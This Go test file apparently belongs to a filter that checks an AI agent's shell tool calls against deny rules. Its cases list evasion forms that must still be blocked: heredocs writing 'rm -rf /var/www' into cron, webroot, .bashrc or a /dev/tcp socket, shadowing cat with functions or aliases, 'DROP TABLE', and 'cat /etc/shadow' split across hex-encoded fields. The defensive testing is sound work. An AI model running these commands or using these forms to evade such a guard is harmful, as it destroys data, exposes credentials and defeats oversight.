package intercept

import (
	"encoding/hex"
	"slices"
	"strings"
	"testing"
)

// 2026-11-27 裁定：把「纯数据 heredoc 正文从匹配面剔除」整体撤销。Bash / shell_open /
// shell_send 的 heredoc 正文一律照改动前的口径参与匹配——原始匹配面（stripFileContent
// 后就是原命令）与解码值都含它。写文档时的误拦由改用 Write 工具避免（其正文本就不参与
// 匹配，2026-11-18 起就是这个口径）。理由：靠静态分析判断「这段正文会不会被执行」每
// 收紧一轮就冒出新的可执行形态（cat 的 &>/&>>/>& 输出目标、tee 自己的 stdout 重定向、
// 执行方路径是变量/通配/$PWD/python -c 内联、source 进来的同名函数……），方向本身有
// 问题。
//
// 本文件所有用例都是「必须命中」：谁要是再想把剔除加回来，它们必须变红。

// TestHeredocNonDocumentDestinationsStillMatched：上一轮裁定的会执行 / 会稍后被加载的
// 落点清单——cron / webroot / 脚本 / 启动文件 / /dev / 设备，以及 cd 改变相对落点等。
// 撤销剔除后一律按原口径参与匹配，必须命中拒绝规则。
func TestHeredocNonDocumentDestinationsStillMatched(t *testing.T) {
	const body = "rm -rf /var/www"
	cases := []struct {
		name    string
		command string
		pattern string
	}{
		{"cron 目录", "cat > /etc/cron.d/p <<'EOF'\n* * * * root " + body + "\nEOF\n", builtinRmRf},
		{"webroot php", "cat > /var/www/html/x.php <<'EOF'\n<?php system(\"" + body + "\");\nEOF\n", builtinRmRf},
		{"tee 写脚本后执行", "tee a.sh <<'EOF'\n" + body + "\nEOF\nbash a.sh\n", builtinRmRf},
		{"cat 带额外参数", "cat -v > a.sh <<'EOF'\n" + body + "\nEOF\n", builtinRmRf},
		{"cat 两个输出重定向", "cat > a.sh > b.txt <<'EOF'\n" + body + "\nEOF\n", builtinRmRf},
		{"函数遮蔽 cat 到脚本", "cat() { sh; }\ncat > a.sh <<'EOF'\n" + body + "\nEOF\n", builtinRmRf},
		{"函数遮蔽 cat 到文档", "cat() { sh; }\ncat > a.md <<'EOF'\n" + body + "\nEOF\n", builtinRmRf},
		{"别名遮蔽 cat", "alias cat='sh -c'\ncat > a.md <<'EOF'\n" + body + "\nEOF\n", builtinRmRf},
		{"cat 到 /dev", "cat > /dev/tcp/1.2.3.4/9001 <<'EOF'\n" + body + "\nEOF\n", builtinRmRf},
		{"追加启动文件", "cat >> ~/.bashrc <<'EOF'\n" + body + "\nEOF\n", builtinRmRf},
		{"authorized_keys", "cat > ~/.ssh/authorized_keys <<'EOF'\n" + body + "\nEOF\n", builtinRmRf},
		{"没有扩展名", "cat > notes <<'EOF'\n" + body + "\nEOF\n", builtinRmRf},
		{"点开头隐藏文件", "cat > .hidden.md <<'EOF'\n" + body + "\nEOF\n", builtinRmRf},
		{"路径含变量", "cat > \"$HOME/a.md\" <<'EOF'\n" + body + "\nEOF\n", builtinRmRf},
		{"sudoers", "cat > /etc/sudoers.d/x <<'EOF'\n" + body + "\nEOF\n", builtinRmRf},
		{"cd 后写相对文档", "cd /etc/cron.d && cat > p <<'EOF'\n" + body + "\nEOF\n", builtinRmRf},
		{"先写相对文档再 cd", "cat > x.md <<'EOF'\n" + body + "\nEOF\ncd /etc/profile.d\n", builtinRmRf},
		{"webroot 下的 html", "cat > /var/www/html/x.html <<'EOF'\n" + body + "\nEOF\n", builtinRmRf},
		{"nginx html 根目录", "cat > /usr/share/nginx/html/index.html <<'EOF'\n" + body + "\nEOF\n", builtinRmRf},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			in := toolInput(t, map[string]any{"command": tc.command})
			r := testRule("tool_input", "regex", tc.pattern)
			dec, matched := interceptorWith(r).Match("Bash", in)
			if !matched {
				t.Fatalf("heredoc 正文一律参与匹配，必须命中，但未命中（input=%s）", in)
			}
			if dec.Action != "deny" {
				t.Fatalf("应判拒绝，got action=%q", dec.Action)
			}
		})
	}
}

// TestDocDestinationExecutedInSameCommand：文档类落点被同一条命令交给解释器时正文会
// 执行，必须命中（撤销剔除此前这些靠「剔除判定里先拦住」，撤销后靠正文本身在匹配面）。
func TestDocDestinationExecutedInSameCommand(t *testing.T) {
	cases := []struct {
		name    string
		command string
	}{
		{"tee 写文档后 bash 执行", "tee summary.md <<'EOF'\nrm -rf /var/www\nEOF\nbash summary.md\n"},
		{"tee 写文档后 sh 执行（相对路径）", "tee data.json <<'EOF'\nrm -rf /var/www\nEOF\nsh ./data.json\n"},
		{"tee 写文档后 source", "tee evidence.log <<'EOF'\nrm -rf /var/www\nEOF\nsource evidence.log\n"},
		{"cat 写文档后 bash 执行", "cat > report.txt <<'EOF'\nrm -rf /var/www\nEOF\nbash report.txt\n"},
		{"cat 写文档后 python3 执行", "cat > notes.md <<'EOF'\nrm -rf /var/www\nEOF\npython3 notes.md\n"},
		{"tee -a 追加后执行", "tee -a runbook.md <<'EOF'\nrm -rf /var/www\nEOF\nsh runbook.md\n"},
		{"cat 写文档后直接执行 ./report.txt", "cat > report.txt <<'EOF'\nrm -rf /var/www\nEOF\n./report.txt\n"},
		{"写 txt 后交给 nginx 当配置", "cat > nginx.conf.txt <<'EOF'\nrm -rf /var/www\nEOF\nnginx -c nginx.conf.txt\n"},
		{"写 txt 后喂给 redis-cli 当命令", "cat > q.txt <<'EOF'\nrm -rf /var/www\nEOF\nredis-cli < q.txt\n"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			in := toolInput(t, map[string]any{"command": tc.command})
			r := testRule("tool_input", "regex", builtinRmRf)
			if dec, matched := interceptorWith(r).Match("Bash", in); !matched || dec.Action != "deny" {
				t.Fatalf("落点被同命令执行，正文必须参与匹配，got matched=%v action=%q（input=%s）", matched, dec.Action, in)
			}
		})
	}
}

// TestHeredocExecutableFormsStillMatched：换人复核这一轮实测出的「正文会执行、上一版
// 已从匹配面消失」的形态，加上更早的那批「必须命中」形态。撤销剔除后它们全部必须命中；
// 谁再想把剔除加回来，这些用例必须变红。
func TestHeredocExecutableFormsStillMatched(t *testing.T) {
	cases := []struct {
		name    string
		command string
		pattern string
	}{
		// —— 换人复核这一轮：重定向落点 / 执行方路径 / 内联执行 / source 同名函数 ——
		{"cat &> 写脚本后执行", "cat &> a.sh <<'EOF'\nrm -rf /var/www\nEOF\nsh a.sh\n", builtinRmRf},
		{"cat &>> 追加脚本后执行", "cat &>> a.sh <<'EOF'\nrm -rf /var/www\nEOF\nsh a.sh\n", builtinRmRf},
		{"cat >& 写脚本后执行", "cat >& a.sh <<'EOF'\nrm -rf /var/www\nEOF\nsh a.sh\n", builtinRmRf},
		{"tee 写脚本 + 自己的 stdout 重定向后执行", "tee a.sh > b.sh <<'EOF'\nrm -rf /var/www\nEOF\nsh a.sh\n", builtinRmRf},
		{"执行方路径是 $PWD", "cat > a.sh <<'EOF'\nrm -rf /var/www\nEOF\n$PWD/a.sh\n", builtinRmRf},
		{"执行方路径是变量", "cat > a.sh <<'EOF'\nrm -rf /var/www\nEOF\nbash \"$RUN\"\n", builtinRmRf},
		{"python -c 内联读取并执行", "cat > payload.sh <<'EOF'\nrm -rf /var/www\nEOF\npython3 -c \"import os; os.system(open('payload.sh').read())\"\n", builtinRmRf},
		{"source 定义 cat() 后再用 cat", "printf 'cat() { sh; }\\n' > /tmp/lib.sh\nsource /tmp/lib.sh\ncat > a.md <<'EOF'\nrm -rf /var/www\nEOF\n", builtinRmRf},

		// —— 更早的「必须命中」形态 ——
		{"bash 后接 heredoc 正文", "bash <<EOF\nrm -rf /var/www\nEOF\n", builtinRmRf},
		{"cat 后接 heredoc 再接管道给 bash", "cat <<'EOF' | bash\nrm -rf /tmp/x\nEOF\n", builtinRmRf},
		{"cat 写脚本 + 不带引号 heredoc 正文命令替换", "cat > s.sh <<EOF\n$(rm -rf /tmp/x)\nEOF\n", builtinRmRf},
		{"cat 带引号 heredoc 写文件但同行有分号", "cat > a.md <<'EOF'\nDROP TABLE users;\nEOF; ls\n", builtinDrop},
		{"cat 写文件 + 不带引号 heredoc 正文含反斜杠", "cat > a.md <<EOF\nDROP TABLE users; # \\\nEOF\n", builtinDrop},
		{"cat 只写 stdout（没有文件重定向）", "cat <<'EOF'\nDROP TABLE users;\nEOF\n", builtinDrop},
		{"heredoc 未闭合（静态解析失败）照常匹配", "cat > a.md <<'EOF'\nDROP TABLE users;\n", builtinDrop},
		{"heredoc 之外的命令正文照旧匹配", "cat > a.md <<'EOF'\nnotes only\nEOF\nrm -rf /var/www\n", builtinRmRf},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			in := toolInput(t, map[string]any{"command": tc.command})
			r := testRule("tool_input", "regex", tc.pattern)
			dec, matched := interceptorWith(r).Match("Bash", in)
			if !matched {
				t.Fatalf("该形态正文必须参与匹配、必须命中，但未命中（input=%s）", in)
			}
			if dec.Action != "deny" {
				t.Fatalf("应判拒绝，got action=%q", dec.Action)
			}
		})
	}
}

// TestRulePriorityOrderPreservedAcrossFaces：一个循环、按规则本来的顺序（priority
// 从高到低）逐条判——低优先级的 ask 只在原始面命中，高优先级的 deny 只在解码值上
// 命中，结果必须是 deny（不能因为「原始面那一轮」先跑而让低优先级 ask 压过它）。
func TestRulePriorityOrderPreservedAcrossFaces(t *testing.T) {
	// ask 命中原始 JSON（`"command":"touch` 逐字出现在原始面），priority=1。
	ask := ruleWith("tool_input", "regex", `"command":"touch`, "ask", 1)
	// deny 只命中解码值：原始 JSON 里换行是字面的 `\n` 两个字符。
	deny := ruleWith("tool_input", "regex", `\nrm -rf`, "deny", 100)
	in := toolInput(t, map[string]any{"command": "touch /tmp/f\nrm -rf /var/www"})

	if !ask.matchString(string(in)) {
		t.Fatalf("前置条件不成立：ask 应命中原始面，input=%s", in)
	}
	if deny.matchString(string(in)) {
		t.Fatalf("前置条件不成立：deny 不该命中原始面，input=%s", in)
	}
	if !deny.matchValues(decodedMatchValues("Bash", in)) {
		t.Fatalf("前置条件不成立：deny 应命中解码值，input=%s", in)
	}

	dec, matched := interceptorWith(deny, ask).Match("Bash", in)
	if !matched {
		t.Fatal("高优先级 deny 在解码值上命中，应判拒绝")
	}
	if dec.Action != "deny" || dec.RuleID != deny.ID {
		t.Fatalf("优先序必须按规则顺序统一判，got action=%q rule=%q", dec.Action, dec.RuleName)
	}
}

// shell_send 的 text / hex / paste 进的是同一个终端：解码值匹配面里要有按实际写进去的那一股
// （hex 解码后的内容更是只有在这里才看得见）。逐个字段看是几段无害的文字，拼起来才是一条命令——
// 不拼的话，「动词在 text、路径在 paste / hex」对任何规则都不可见。
func TestShellSendStreamIsPartOfTheMatchSurface(t *testing.T) {
	hexOf := func(s string) []string {
		out := make([]string, len(s))
		for i := 0; i < len(s); i++ {
			out[i] = hex.EncodeToString([]byte{s[i]})
		}
		return out
	}
	read := testRule("tool_input", "regex", `cat /etc/shadow`)

	in := toolInput(t, map[string]any{"session_id": "s1", "text": "cat", "hex": hexOf(" /etc/shadow")})
	for _, v := range inputStrings(in) {
		if strings.Contains(v, "/etc/shadow") {
			t.Fatalf("前置条件不成立：单个字符串值里不该看得见路径，%q", v)
		}
	}
	if values := decodedMatchValues("shell_send", in); !slices.Contains(values, "cat /etc/shadow") {
		t.Fatalf("匹配面里应有实际写进终端的那一股，实际 %q", values)
	}
	if _, matched := interceptorWith(read).Match("shell_send", in); !matched {
		t.Fatal("规则应能在拼起来的那一股上命中")
	}

	// submit 是回车：后面的内容另起一行，不会被拼成同一条命令。
	withEnter := toolInput(t, map[string]any{"session_id": "s1", "text": "cat", "submit": true, "paste": " /etc/shadow"})
	if _, matched := interceptorWith(read).Match("shell_send", withEnter); matched {
		t.Fatal("回车之后的 paste 是另起一行，不该被当成同一条命令")
	}

	// keys 同样是写进终端的那一股：space / tab 是真实分隔符（SDK 按 text → 回车 → keys →
	// hex → paste 拼接），把 text 与 hex 连成一条命令；不拼的话「动词在 text、路径在 hex」
	// 仍然对规则不可见。
	keyed := toolInput(t, map[string]any{"session_id": "s1", "text": "cat", "keys": []string{"space"}, "hex": hexOf("/etc/shadow")})
	if values := decodedMatchValues("shell_send", keyed); !slices.Contains(values, "cat /etc/shadow") {
		t.Fatalf("keys 里的 space 应拼成真实分隔符，实际 %q", values)
	}
	if _, matched := interceptorWith(read).Match("shell_send", keyed); !matched {
		t.Fatal("规则应能在 keys 拼出的那一股上命中")
	}
	tabbed := toolInput(t, map[string]any{"session_id": "s1", "text": "cat", "keys": []string{"tab"}, "hex": hexOf("/etc/shadow")})
	if values := decodedMatchValues("shell_send", tabbed); !slices.Contains(values, "cat\t/etc/shadow") {
		t.Fatalf("keys 里的 tab 应拼成制表符，实际 %q", values)
	}

	// 别的工具的匹配面不变：只有各个字符串值。
	plain := decodedMatchValues("Bash", toolInput(t, map[string]string{"command": "ls", "cwd": "/tmp"}))
	slices.Sort(plain)
	if !slices.Equal(plain, []string{"/tmp", "ls"}) {
		t.Fatalf("Bash 的匹配面应只有字符串值，实际 %q", plain)
	}
}
